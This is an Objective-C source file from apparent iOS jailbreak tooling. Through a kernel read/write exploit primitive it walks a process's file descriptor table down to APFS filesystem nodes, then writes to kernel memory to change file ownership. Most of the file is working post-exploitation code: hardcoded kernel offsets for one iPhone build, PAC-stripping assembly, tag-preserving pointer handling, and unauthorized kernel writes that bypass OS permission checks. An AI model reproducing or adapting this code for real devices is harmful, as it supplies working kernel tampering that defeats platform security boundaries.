//
//  XFKernel.m
//  xattrfix27
//

#import "XFKernel.h"
#import "XFLog.h"

#import "terminus/krw/krw.h"

#import <errno.h>
#import <fcntl.h>
#import <inttypes.h>
#import <limits.h>
#import <stddef.h>
#import <stdint.h>
#import <stdio.h>
#import <string.h>
#import <sys/stat.h>
#import <unistd.h>

// apfs_fsnode, verbatim from lara/kexploit/pe/apfs.m. Only uid, gid and mode
// are ever touched, but the whole layout is kept so offsetof() stays correct.
struct apfs_fsnode {
    uint8_t             type;
    uint8_t             _type_pad[7];
    uint64_t            ino;

    union {
        uint64_t        jhash_prev;
        struct {
            uint32_t    _jhash_prev_lo;
            uint16_t    xattr_count;
            uint16_t    xattr_flags;
        };
    };

    uint64_t            jhash_next;

    union {
        uint64_t        parent_ino_or_owner_vnode;
        struct {
            uint32_t    parent_ino_lo;
            uint16_t    parent_sub;
            uint16_t    _parent_pad;
        };
    };

    uint32_t            nstream_id;

    union {
        uint32_t        internal_flags;
        struct {
            uint8_t     reclaim_flag;
            uint8_t     busy_flag;
            uint16_t    internal_flags_hi;
        };
    };

    void                *jhash_gate;

    union {
        uint64_t        internal_link;
        struct {
            uint8_t     _link_base;
            uint8_t     snap_rename_flag;
            uint16_t    _link_pad;
            uint32_t    snap_mount_state;
        };
    };

    uint64_t            graft_state;
    uint64_t            snap_state;
    uint64_t            fake_getattr_data;
    uint64_t            mnomap_data;
    uint64_t            cleanup_data;

    union {
        uint64_t        crypto_state;
        struct {
            uint8_t     _crypto_base;
            uint8_t     crypto_class;
            uint8_t     crypto_flags;
            uint8_t     _crypto_pad;
            uint32_t    crypto_extra;
        };
    };

    uint32_t            bsd_flags;
    uint32_t            gen_flags;
    uint64_t            mmap_state;
    uid_t               uid;
    gid_t               gid;
    uint16_t            mode;
    uint16_t            open_refcnt;
    uint32_t            ino_flags_ext;
    uint64_t            raw_enc_data;
};

// Kernel offsets for this exact build. They come from ios-offsets-db's LARA
// profile for iPhone19,2 / 24B156 (68/68 complete, kernel_uuid A0C8555D-...,
// the uuid this device reports), i.e. the same table lara-f2 ships and runs on
// iOS 27. Not derived here, not guessed here.
//
// p_fd = 0xd0 is independently confirmed by the proc dump on this device: three
// consecutive ints 50 / 4 / 4 sit at +0xe4, and struct filedesc puts fd_nfiles,
// fd_afterlast and fd_freefile at base+0x14/+0x18/+0x1c, so the filedesc base is
// 0xd0 and fd_ofiles is 0x28 inside it.
static const uint32_t kOffProcPFd = 0xd0;
// From ios-offsets-db profiles/lara/iphone19,2-24b156.json (carrier_offsets),
// kernel_uuid A0C8555D-C0C2-3341-97E8-01ED41ADE7A2 - the uuid this device
// reports. 68/68 complete, and the same values lara-f2 ships.
static const uint32_t kOffFiledescFdOfiles = 0x28;
static const uint32_t kOffFsnodeIno = 8;   // struct apfs_fsnode { type; pad[7]; ino; }
static const uint32_t kOffFileprocFpGlob = 0x10;
static const uint32_t kOffFileglobFgData = 0x38;
static const uint32_t kOffVnodeVData = 0xe0;
// fd_cdir, needed by probe path 'A'. struct filedesc puts it at base+0x48; the
// device dump showed a plain tagged pointer there (0xf9fffe28d8744a00), i.e.
// no PAC signature to deal with, unlike fd_ofiles.
static const uint32_t kOffFiledescFdCdir = 0x48;

static BOOL gSessionReady;
static uint64_t gSelfProc;
static NSString *gSessionNote;
/// How the allproc walk ended, so a failure on a new build is diagnosable
/// instead of just "not found".
static NSString *gWalkNote;

// Pointer handling, taken verbatim from lara-f2 (lara/kexploit/pe/xpaci.h and
// lara_profile_normalize_ptr / lara_profile_preserve_tag /
// lara_profile_is_kptr / lara_profile_is_kernel_va), with the constants that
// ios-offsets-db publishes for iphone19,2-24b156 baked in.
//
// The reason this replaces the previous code: XPACD was the wrong instruction.
// fd_ofiles is declared XNU_PTRAUTH_SIGNED_PTR, so the stored value is a signed
// pointer, and XPACD - the data key - left signature bits behind. The residue
// looked like a kernel address, so the range check passed and the next read
// paniched. XPACI is the instruction-key strip and is what lara-f2 uses.
//
// The profile also describes a wide VA layout: 42-bit addresses with a real
// top-byte MTE tag. Canonicalising must therefore mask to 42 bits and
// sign-extend, and a pointer handed back to the read primitive should keep the
// tag the original value carried. For fd_ofiles 0xeb937e1f41cd6400 that gives
// 0xfffffe1f41cd6400 canonical, or 0xebfffe1f41cd6400 with the tag preserved -
// both inside the profile's kernel range 0xfffffe0000000000..0xfffffe8000000000.
static const uint64_t kVAWidthMask = 0x3ffffffffffULL;      // va_mask, bits=42
static const uint64_t kVASignBit = 0x20000000000ULL;        // sign_bit
static const uint64_t kVASignExtend = 0xfffffc0000000000ULL; // sign_extend_mask
static const uint64_t kVATagMask = 0xff00000000000000ULL;   // tag_mask, shift 56

/// The exact canonicalisation lara-f2 applies before range checks.
static uint64_t NormalizePointer(uint64_t raw) {
    if (!raw) return 0;
    uint64_t value = raw & kVAWidthMask;
    if (value & kVASignBit) value |= kVASignExtend;
    return value;
}

/// lara_profile_preserve_tag: canonical address plus whatever tag the raw value
/// carried, which is what the carrier expects to be handed back.
__attribute__((unused))
static uint64_t PreserveTag(uint64_t raw, uint64_t resolved) {
    uint64_t canonical = NormalizePointer(resolved);
    uint64_t tag = raw & kVATagMask;
    if (tag) return (canonical & ~kVATagMask) | tag;
    return canonical;
}

/// lara_profile_is_kptr: only the top-byte tag may differ from the canonical
/// form, and the canonical form must sit in the kernel half.
static BOOL IsKernelPointer(uint64_t raw) {
    if (!raw) return NO;
    uint64_t canonical = NormalizePointer(raw);
    if ((canonical & 0xffff000000000000ULL) != 0xffff000000000000ULL ||
        canonical == 0xffffffffffffffffULL) {
        return NO;
    }
    return (raw & ~kVATagMask) == (canonical & ~kVATagMask);
}

/// lara_profile_is_kernel_va: is_kptr plus the profile's kernel VA ranges.
static BOOL IsKernelVA(uint64_t raw) {
    if (!IsKernelPointer(raw)) return NO;
    uint64_t canonical = NormalizePointer(raw);
    return (canonical >= 0xffffff8000000000ULL && canonical < 0xffffffff00000000ULL) ||
           (canonical >= 0xfffffe0000000000ULL && canonical < 0xfffffe8000000000ULL);
}

/// XPACI X0, the instruction-key strip. Same encoding lara-f2 uses.
static uint64_t XPACI(uint64_t value) {
    register uint64_t x0 __asm__("x0") = value;
    __asm__ volatile(".long 0xDAC143E0" : "+r"(x0));
    return x0;
}

/// xpaci, exactly as lara-f2 defines it: canonical address with the top-byte tag
/// restored from the raw value.
///
/// The tag must survive. Two runs settled this against my own reasoning:
///
///   kread32 0xf7fffe2eacbdf220 …  ->  ok = 0x26f      (tag kept)
///   kread32 0xfffffe2eacbdf220 …  ->  38s, then panic (tag stripped)
///
/// A previous build handed Terminus the canonical form, on the theory that its
/// IsCanonicalKernelAddress only forgives a tag in bits 59:56 and would reject
/// 0xf7fffe... as out of range. It does accept the tagged form, and stripping
/// the tag is what faults: the kernel performs a memory-tag check against the
/// address it is handed, so a canonical address for tagged memory is a mismatch.
/// Range checks use NormalizePointer; the carrier gets PreserveTag.
static uint64_t PACStrip(uint64_t raw) {
    if (!raw) return 0;
    uint64_t resolved = raw;
    if ((raw & 0xFFFFFF0000000000ULL) != 0xFFFFFF0000000000ULL) {
        resolved = XPACI(raw);
    }
    return PreserveTag(raw, resolved);
}

static BOOL KRead32(uint64_t address, uint32_t *out) {
    // The address is passed through untouched. Canonicalising it here is what
    // made the very first read of Acquire Access hang and take the kernel down:
    // the tag has to match the memory being read.
    XFLogMarker(@"kread32 0x%llx …", (unsigned long long)address);
    uint32_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof value) != 0) {
        XFLogMarker(@"kread32 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kread32 0x%llx ok = 0x%x", (unsigned long long)address, value);
    *out = value;
    return YES;
}

static BOOL KRead64(uint64_t address, uint64_t *out) {
    XFLogMarker(@"kread64 0x%llx …", (unsigned long long)address);
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof value) != 0) {
        XFLogMarker(@"kread64 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kread64 0x%llx ok = 0x%llx", (unsigned long long)address,
              (unsigned long long)value);
    *out = value;
    return YES;
}

/// 32-bit store, read-modify-write so the neighbouring field survives. Goes
/// through the session's checked buffer write: on a socket carrier this is a
/// plain copy, never a zero-then-max composition.
static BOOL KWrite32(uint64_t address, uint32_t value) {
    uint64_t aligned = address & ~7ULL;
    uint32_t offset = (uint32_t)(address - aligned);
    uint64_t word = 0;
    if (!KRead64(aligned, &word)) return NO;

    uint8_t bytes[8];
    memcpy(bytes, &word, 8);
    memcpy(bytes + offset, &value, sizeof value);
    XFLogMarker(@"kwrite32 0x%llx = 0x%x (was 0x%llx) …",
                (unsigned long long)address, value,
                (unsigned long long)word);
    if (krw_kwritebuf(aligned, bytes, sizeof bytes) != 0) {
        XFLogMarker(@"kwrite32 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kwrite32 0x%llx wrote", (unsigned long long)address);

    uint64_t check = 0;
    if (!KRead64(aligned, &check)) return NO;
    uint32_t readback = 0;
    memcpy(&readback, ((uint8_t *)&check) + offset, sizeof readback);
    return readback == value;
}

/// Every hop of the fd-to-vnode chain, logged. Returns the vnode, or 0 with the
/// failing hop named in `note`. Used by both the read-only inspection and the
/// chown pass, so a diagnosis can never describe a different path than the one
/// the write would take.
/// getvnodefor(), copied from lara/kexploit/pe/apfs.m. That file is unchanged in
/// lara-f2 apart from its #import, which means the author kept using it against
/// iOS 27 - so the arithmetic here is the shape he validated, not something I
/// invented. Each hop is PAC-stripped with xpaci before it is followed.
static uint64_t VnodeForPathAnnotated(const char *path, NSString **note) {
    if (!gSelfProc || !IsKernelPointer(gSelfProc)) {
        if (note) *note = @"no proc address";
        return 0;
    }

    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        if (note) *note = [NSString stringWithFormat:
            @"open failed for %s (errno %d)", path, errno];
        return 0;
    }

    uint64_t table = 0;
    if (!KRead64(gSelfProc + kOffProcPFd + kOffFiledescFdOfiles, &table)) {
        close(fd);
        if (note) *note = @"fd_ofiles unreadable";
        return 0;
    }
    table = PACStrip(table);
    if (!IsKernelVA(table)) {
        close(fd);
        if (note) *note = [NSString stringWithFormat:
            @"fd_ofiles raw resolves to 0x%llx, outside the kernel VA ranges",
            (unsigned long long)NormalizePointer(table)];
        return 0;
    }

    uint64_t fileproc = 0;
    if (!KRead64(table + 8ULL * (uint64_t)fd, &fileproc)) {
        close(fd);
        if (note) *note = @"fd_ofiles[fd] unreadable";
        return 0;
    }
    fileproc = PACStrip(fileproc);
    if (!IsKernelVA(fileproc)) {
        close(fd);
        if (note) *note = [NSString stringWithFormat:
            @"fd_ofiles[%d] is not a fileproc", fd];
        return 0;
    }

    uint64_t fpglob = 0;
    if (!KRead64(fileproc + kOffFileprocFpGlob, &fpglob)) {
        close(fd);
        if (note) *note = @"fp_glob unreadable";
        return 0;
    }
    fpglob = PACStrip(fpglob);
    if (!IsKernelVA(fpglob)) {
        close(fd);
        if (note) *note = @"fp_glob is not a kernel pointer";
        return 0;
    }

    uint64_t vnode = 0;
    if (!KRead64(fpglob + kOffFileglobFgData, &vnode)) {
        close(fd);
        if (note) *note = @"fg_data unreadable";
        return 0;
    }
    vnode = PACStrip(vnode);
    close(fd);
    if (!IsKernelVA(vnode)) {
        if (note) *note = @"fg_data is not a vnode";
        return 0;
    }
    return vnode;
}

static uint64_t FsNodeForPathAnnotated(const char *path, NSString **note) {
    uint64_t vnode = VnodeForPathAnnotated(path, note);
    if (!vnode) return 0;
    uint64_t fsnode = 0;
    if (!KRead64(vnode + kOffVnodeVData, &fsnode)) {
        if (note) *note = @"v_data unreadable";
        return 0;
    }
    fsnode = PACStrip(fsnode);
    if (!IsKernelPointer(fsnode)) {
        if (note) *note = [NSString stringWithFormat:
            @"v_data 0x%llx is not an fsnode", (unsigned long long)fsnode];
        return 0;
    }
    return fsnode;
}

static uint64_t FsNodeForPath(const char *path) {
    return FsNodeForPathAnnotated(path, NULL);
}

NSString *XFKernelDescribeSession(void) {
    KRWInfo info = krw_info();
    KRWProcessLayout layout;
    BOOL haveLayout = krw_process_layout(&layout);
    return [NSString stringWithFormat:
        @"session krw=%d chown=%d slide=0x%llx caps=0x%llx self_proc=0x%llx "
        @"layout=%d allproc=0x%llx pd@0x%x",
        krw_is_ready() ? 1 : 0, gSessionReady ? 1 : 0,
        (unsigned long long)info.kernelSlide,
        (unsigned long long)info.capabilities,
        (unsigned long long)gSelfProc, haveLayout ? 1 : 0,
        haveLayout ? (unsigned long long)layout.allproc : 0ULL,
        haveLayout ? layout.procPidOffset : 0];
}

NSString *XFKernelBeginChown(uint64_t selfProc) {
    gSessionReady = NO;
    gSelfProc = 0;
    gSessionNote = nil;
    gWalkNote = nil;

    XFLogMarker(@"chown: begin");
    if (!krw_is_ready()) {
        gSessionNote = @"no live KRW session";
        XFLogMarker(@"chown: %@", gSessionNote);
        return gSessionNote;
    }

    // A checked non-zero store is the whole point: the uid is neither zero nor
    // unsigned-max, so a carrier that can only compose zero + max would have to
    // blank the field first. Refuse rather than risk a live vnode with uid 0.
    KRWInfo info = krw_info();
    BOOL canWrite = (info.capabilities & KRWCapabilityArbitraryMappedWrite) ||
                    (info.capabilities & KRWCapabilityExactRelayRestore);
    if (!canWrite) {
        gSessionNote = [NSString stringWithFormat:
            @"carrier has no checked non-zero write (caps=0x%llx)",
            (unsigned long long)info.capabilities];
        return gSessionNote;
    }

    KRWProcessLayout layout;
    if (!krw_process_layout(&layout) || !layout.allproc) {
        gSessionNote = @"patchfinder did not produce a process layout";
        return gSessionNote;
    }

    // The proc comes from the line Terminus prints while it walks allproc for
    // the sandbox patch. Re-walking allproc here is what panicked this device:
    // that walk is roughly a hundred socket reads, and each one drives the ANE
    // queue. Starting from Terminus' own answer makes the whole chown pass a
    // single verification read plus the fd chain below.
    if (!selfProc || !IsKernelPointer(selfProc)) {
        gSessionNote = @"Terminus did not report our own proc this run";
        return gSessionNote;
    }

    // One read to prove the address really is our proc before anything is
    // written through it.
    uint32_t pidAtProc = 0;
    if (!KRead32(selfProc + layout.procPidOffset, &pidAtProc) ||
        (int32_t)pidAtProc != getpid()) {
        gSessionNote = [NSString stringWithFormat:
            @"proc 0x%llx does not carry our pid %d (read %d)",
            (unsigned long long)selfProc, getpid(), (int32_t)pidAtProc];
        return gSessionNote;
    }
    gSelfProc = selfProc;
    gWalkNote = [NSString stringWithFormat:@"proc 0x%llx pid %d (from Terminus)",
                 (unsigned long long)selfProc, getpid()];

    gSessionReady = YES;
    return nil;
}

/// Confirms the walk reached this exact bundle, then reports uid/gid.
///
/// The walk itself is lara-f2's fixed path - fd_ofiles, fd_ofiles[fd], fp_glob,
/// fg_data, v_data - so there are no candidates to try any more. What remains is
/// proof that it landed on the right object before anything is written, and ino
/// is the only field that can supply it: every bundle on this volume is 33:33,
/// so agreeing on uid would be consistent with any of them.
/// The vnode for a path over path 'A': fd_cdir, then v_data.
static uint64_t VnodeViaCdir(const char *path, NSString **note) {
    if (!gSelfProc || !IsKernelPointer(gSelfProc)) {
        if (note) *note = @"A: no proc address";
        return 0;
    }
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        if (note) *note = [NSString stringWithFormat:@"A: open failed (errno %d)", errno];
        return 0;
    }
    int saved = open(".", O_RDONLY);
    if (saved < 0 || fchdir(fd) != 0) {
        if (note) *note = [NSString stringWithFormat:@"A: fchdir failed (errno %d)", errno];
        if (saved >= 0) close(saved);
        close(fd);
        return 0;
    }
    uint64_t vnode = 0;
    BOOL ok = KRead64(gSelfProc + kOffProcPFd + kOffFiledescFdCdir, &vnode);
    vnode = PACStrip(vnode);
    if (saved >= 0) fchdir(saved);
    close(saved);
    close(fd);
    if (!ok) { if (note) *note = @"A: fd_cdir unreadable"; return 0; }
    if (!IsKernelPointer(vnode)) {
        if (note) *note = [NSString stringWithFormat:@"A: fd_cdir 0x%llx is not a vnode",
                           (unsigned long long)vnode];
        return 0;
    }
    return vnode;
}

BOOL XFKernelReadFsnodeField(uint64_t fsnode, int field, uint64_t *out) {
    if (!IsKernelPointer(fsnode) || !out) return NO;
    // 0 = ino at +0x08, 1 = the uid/gid qword at +0x80 (uid low, gid high).
    const uint32_t offset = (field == 0) ? kOffFsnodeIno
                                         : offsetof(struct apfs_fsnode, uid);
    return KRead64(fsnode + offset, out);
}

uint64_t XFKernelProbePath(char which, const char *filePath,
                           NSString *_Nullable *_Nullable note) {
    if (which == 'A' || which == 'B') {
        if (which == 'A') {
            uint64_t vnode = VnodeViaCdir(filePath, note);
            if (!vnode) return 0;
            uint64_t fsnode = 0;
            if (!KRead64(vnode + kOffVnodeVData, &fsnode)) {
                if (note) *note = @"A: vnode+0xe0 unreadable";
                return 0;
            }
            fsnode = PACStrip(fsnode);
            if (!IsKernelPointer(fsnode)) {
                if (note) *note = [NSString stringWithFormat:
                    @"A: vnode+0xe0 = 0x%llx is not an fsnode",
                    (unsigned long long)fsnode];
                return 0;
            }
            return fsnode;
        }
        return FsNodeForPathAnnotated(filePath, note);
    }

    // C and D reuse the cdir vnode but read v_data from a different offset -
    // the window scan showed kernel pointers at 0xb8 and 0xd0 as well, and if
    // 0xe0 is wrong one of them is the next candidate.
    uint64_t vnode = VnodeViaCdir(filePath, note);
    if (!vnode) return 0;
    const uint32_t offset = (which == 'C') ? 0xb8 : 0xd0;
    uint64_t fsnode = 0;
    if (!KRead64(vnode + offset, &fsnode)) {
        if (note) *note = [NSString stringWithFormat:@"%c: vnode+0x%x unreadable",
                           which, offset];
        return 0;
    }
    fsnode = PACStrip(fsnode);
    if (!IsKernelPointer(fsnode)) {
        if (note) *note = [NSString stringWithFormat:
            @"%c: vnode+0x%x = 0x%llx is not a pointer", which, offset,
            (unsigned long long)fsnode];
        return 0;
    }
    return fsnode;
}

NSString *XFKernelConfirmChain(const char *path, void (^emit)(NSString *)) {
    NSMutableString *report = [NSMutableString string];
    void (^line)(NSString *) = ^(NSString *text) {
        [report appendString:text];
        [report appendString:@"\n"];
        if (emit) emit(text);
    };

    if (!krw_is_ready() || !gSelfProc) {
        line(@"not run: needs a live session and a proc address");
        return report;
    }

    struct stat expect;
    if (lstat(path, &expect) != 0) {
        line([NSString stringWithFormat:@"lstat failed (errno %d)", errno]);
        return report;
    }
    line([NSString stringWithFormat:@"target ino=%ju uid=%u",
          (uintmax_t)expect.st_ino, expect.st_uid]);

    NSString *note = nil;
    uint64_t fsnode = FsNodeForPathAnnotated(path, &note);
    if (!fsnode) {
        line([NSString stringWithFormat:@"walk failed: %@", note ?: @"unknown"]);
        return report;
    }
    line([NSString stringWithFormat:@"fsnode 0x%llx", (unsigned long long)fsnode]);

    uint64_t ino = 0;
    uint64_t idWord = 0;
    const BOOL haveIno = KRead64(fsnode + kOffFsnodeIno, &ino);
    const BOOL haveIds =
        KRead64(fsnode + offsetof(struct apfs_fsnode, uid), &idWord);
    uint32_t uid = 0, gid = 0;
    memcpy(&uid, &idWord, sizeof uid);
    memcpy(&gid, ((uint8_t *)&idWord) + 4, sizeof gid);

    if (!haveIno) {
        line([NSString stringWithFormat:@"ino unreadable: %@", krw_last_error()]);
        return report;
    }
    line([NSString stringWithFormat:@"ino: kernel %llu / stat %ju — %@",
          (unsigned long long)ino, (uintmax_t)expect.st_ino,
          ino == (uint64_t)expect.st_ino ? @"MATCH" : @"NO MATCH"]);
    if (haveIds) {
        line([NSString stringWithFormat:@"uid/gid: kernel %u/%u / stat %u/%u",
              uid, gid, expect.st_uid, expect.st_gid]);
    }

    if (ino == (uint64_t)expect.st_ino && haveIds && uid == expect.st_uid) {
        line(@"CHAIN CONFIRMED — this fsnode is that bundle and uid is the field "
             @"about to change");
    } else if (ino == (uint64_t)expect.st_ino) {
        line(@"ino matches but uid does not; inspect before writing");
    } else {
        line(@"CHAIN NOT CONFIRMED — no write may follow");
    }
    return report;
}

NSString *XFKernelDumpProcWindow(uint64_t proc, uint64_t offset,
                                 uint64_t length, void (^emit)(NSString *)) {
    NSMutableString *report = [NSMutableString string];
    void (^line)(NSString *) = ^(NSString *text) {
        [report appendString:text];
        [report appendString:@"\n"];
        if (emit) emit(text);
    };

    if (!krw_is_ready()) {
        line(@"not run: no live KRW session");
        return report;
    }
    if (!proc) {
        line(@"not run: no proc address was supplied");
        return report;
    }

    const uint64_t window = length ? length : 0x80;
    if (window > 0x400) {
        line(@"requested window is too large (max 0x400)");
        return report;
    }
    line([NSString stringWithFormat:@"proc=0x%llx window=+0x%llx..+0x%llx, "
              @"%llu qwords, nothing is dereferenced",
          (unsigned long long)proc, (unsigned long long)offset,
          (unsigned long long)(offset + window),
          (unsigned long long)(window / 8)]);

    // One qword at a time, emitted as it arrives. A single 0x200-byte read
    // through this transport takes minutes, and reporting nothing until it
    // finished is what made the button look dead; streaming means the first
    // line appears immediately and progress is visible throughout.
    for (uint64_t at = 0; at + 8 <= window; at += 8) {
        uint64_t value = 0;
        const uint64_t address = proc + offset + at;
        if (krw_kreadbuf(address, &value, sizeof value) != KRWStatusOK) {
            line([NSString stringWithFormat:@"  +0x%03llx  read failed: %@",
                  (unsigned long long)(offset + at), krw_last_error()]);
            return report;
        }
        const BOOL pointer = IsKernelPointer(value);
        line([NSString stringWithFormat:@"  +0x%03llx  %016llx  %@",
              (unsigned long long)(offset + at), (unsigned long long)value,
              pointer ? @"<kernel pointer>" :
                  (value < 0x100000 ? @"<small int>" : @"")]);
    }

    line(@"done: nothing was dereferenced or written");
    return report;
}

/// One inspection of one path: walk it, then check the uid the kernel reports
/// against the uid stat(2) reports. The two are measured by different routes -
/// one through the chain being tested, one through the filesystem - so agreement
/// is evidence about the chain, not a restatement of it.
static void InspectOne(NSMutableString *report, const char *path,
                       NSString *label) {
    struct stat expect;
    if (lstat(path, &expect) != 0) {
        [report appendFormat:@"\n%@: %s — lstat failed (errno %d)\n",
            label, path, errno];
        return;
    }

    NSString *note = nil;
    uint64_t fsnode = FsNodeForPathAnnotated(path, &note);
    [report appendFormat:@"\n%@: %s\n", label, path];
    [report appendFormat:@"  stat says uid=%u gid=%u mode=%04o dev=%ju ino=%ju\n",
        expect.st_uid, expect.st_gid, (unsigned)(expect.st_mode & 07777),
        (uintmax_t)expect.st_dev, (uintmax_t)expect.st_ino];

    if (!fsnode) {
        [report appendFormat:@"  walk failed: %@\n", note ?: @"unknown"];
        return;
    }

    // ino first, because it is the only field here that identifies the object
    // rather than describing it: uid/gid of 33/33 are shared by every bundle on
    // this volume, so agreeing on them would prove nothing. ino is unique per
    // filesystem object, and stat(2) reports the same number through a
    // completely different route.
    uint64_t kernelIno = 0;
    BOOL haveIno = KRead64(fsnode + kOffFsnodeIno, &kernelIno);
    uint32_t kernelUid = 0, kernelGid = 0, kernelMode = 0;
    BOOL haveUid = KRead32(fsnode + offsetof(struct apfs_fsnode, uid), &kernelUid);
    BOOL haveGid = KRead32(fsnode + offsetof(struct apfs_fsnode, gid), &kernelGid);
    BOOL haveMode = KRead32(fsnode + offsetof(struct apfs_fsnode, mode), &kernelMode);

    [report appendFormat:@"  fsnode ino: kernel %@ / stat %ju — %@\n",
        haveIno ? [NSString stringWithFormat:@"%llu", (unsigned long long)kernelIno]
                : @"unreadable",
        (uintmax_t)expect.st_ino,
        haveIno && kernelIno == (uint64_t)expect.st_ino ? @"MATCH"
            : @"NO MATCH"];

    // Plain buffers rather than -UTF8String: that returns a pointer into an
    // autoreleased string, so three of them in one variadic call is a lifetime
    // question that does not need to be asked.
    char uidText[16] = "?";
    char gidText[16] = "?";
    char modeText[16] = "?";
    if (haveUid) snprintf(uidText, sizeof uidText, "%u", kernelUid);
    if (haveGid) snprintf(gidText, sizeof gidText, "%u", kernelGid);
    if (haveMode) snprintf(modeText, sizeof modeText, "%04o", kernelMode);
    [report appendFormat:@"  fsnode 0x%llx -> uid=%s gid=%s mode=%s\n",
        (unsigned long long)fsnode, uidText, gidText, modeText];

    // The verdict. ino decides, because it is the one value that cannot
    // coincide by accident: matching uid/gid only says both are bundles, while
    // matching ino says this is *that* bundle.
    if (haveIno && kernelIno == (uint64_t)expect.st_ino) {
        [report appendFormat:@"  VERDICT: ino matches (%ju), so the chain reaches "
            @"this exact object — uid/gid also %@\n",
            (uintmax_t)expect.st_ino,
            (haveUid && haveGid && kernelUid == expect.st_uid &&
             kernelGid == expect.st_gid) ? @"agree" : @"DISAGREE, inspect further"];
    } else if (haveIno) {
        [report appendFormat:@"  VERDICT: ino MISMATCH (kernel %llu vs stat %ju) — "
            @"the chain reached a different object; no write may follow\n",
            (unsigned long long)kernelIno, (uintmax_t)expect.st_ino];
    } else {
        [report appendString:@"  VERDICT: ino unreadable — no conclusion\n"];
    }
}

NSString *XFKernelInspectPath(const char *path) {
    NSMutableString *report = [NSMutableString string];

    if (!krw_is_ready()) {
        [report appendString:@"not run: no live KRW session"];
        return report;
    }
    if (!gSelfProc) {
        [report appendString:@"not run: no self proc (Acquire Access must report "
                              @"one first)"];
        return report;
    }

    [report appendFormat:@"session slide=0x%llx proc=0x%llx",
        (unsigned long long)krw_info().kernelSlide,
        (unsigned long long)gSelfProc];

    InspectOne(report, path, @"target");

    // A second walk over something this process provably owns. If both paths
    // agree with their stat(), one lucky pointer cannot have carried the test.
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask].firstObject;
    NSString *reference = [documents URLByAppendingPathComponent:
        @"xattrfix27.log"].path;
    if (reference.length) {
        InspectOne(report, reference.fileSystemRepresentation,
                   @"reference (this app's own file)");
    }

    [report appendFormat:@"\nNo kernel write was performed by this inspection."];
    return report;
}

int XFKernelOwnPath(const char *path, uid_t uid, gid_t gid,
                    NSString *_Nullable *_Nullable detail) {
    if (!gSessionReady) {
        if (detail) *detail = gSessionNote ?: @"chown pass was not armed";
        return -1;
    }

    XFLogMarker(@"chown: resolve fsnode for %s", path);
    uint64_t fsnode = FsNodeForPath(path);
    if (!fsnode) {
        if (detail) *detail = [NSString stringWithFormat:
            @"vnode/fsnode unresolved for %s", path];
        return -1;
    }

    // Guard before any write. ino is checked first: uid/gid agree for every
    // bundle on this volume, so equality there is no evidence at all, whereas
    // ino comes from the same object only if the whole chain is right. The uid
    // check is kept as a second gate because uid is the field about to move.
    struct stat before;
    uint64_t kernelIno = 0;
    uint32_t kernelUid = 0;
    if (stat(path, &before) != 0 ||
        !KRead64(fsnode + kOffFsnodeIno, &kernelIno) ||
        !KRead32(fsnode + offsetof(struct apfs_fsnode, uid), &kernelUid)) {
        if (detail) *detail = [NSString stringWithFormat:
            @"could not cross-check %s", path];
        return -1;
    }
    if (kernelIno != (uint64_t)before.st_ino) {
        if (detail) *detail = [NSString stringWithFormat:
            @"ino mismatch on %s (stat %ju, kernel %llu) — this is not the object "
            @"we think it is; refusing to write",
            path, (uintmax_t)before.st_ino, (unsigned long long)kernelIno];
        return -1;
    }
    if (kernelUid != before.st_uid) {
        if (detail) *detail = [NSString stringWithFormat:
            @"uid mismatch on %s (stat uid=%u, kernel uid=%u) — refusing to write",
            path, before.st_uid, kernelUid];
        return -1;
    }

    XFLogMarker(@"chown: guard passed, writing uid/gid on %s", path);
    BOOL ok = KWrite32(fsnode + offsetof(struct apfs_fsnode, uid), uid);
    ok = ok && KWrite32(fsnode + offsetof(struct apfs_fsnode, gid), gid);
    XFLogMarker(@"chown: writes %@ for %s", ok ? @"ok" : @"failed", path);

    sync();
    sync();
    sync();

    struct stat after;
    if (stat(path, &after) != 0) {
        if (detail) *detail = [NSString stringWithFormat:
            @"stat failed after write on %s", path];
        return -1;
    }
    if (!ok || after.st_uid != uid || after.st_gid != gid) {
        if (detail) *detail = [NSString stringWithFormat:
            @"write did not take on %s (want %u/%u, got %u/%u)",
            path, uid, gid, after.st_uid, after.st_gid];
        return -1;
    }

    if (detail) *detail = [NSString stringWithFormat:
        @"%s: %u/%u -> %u/%u", path, before.st_uid, before.st_gid,
        after.st_uid, after.st_gid];
    return 0;
}
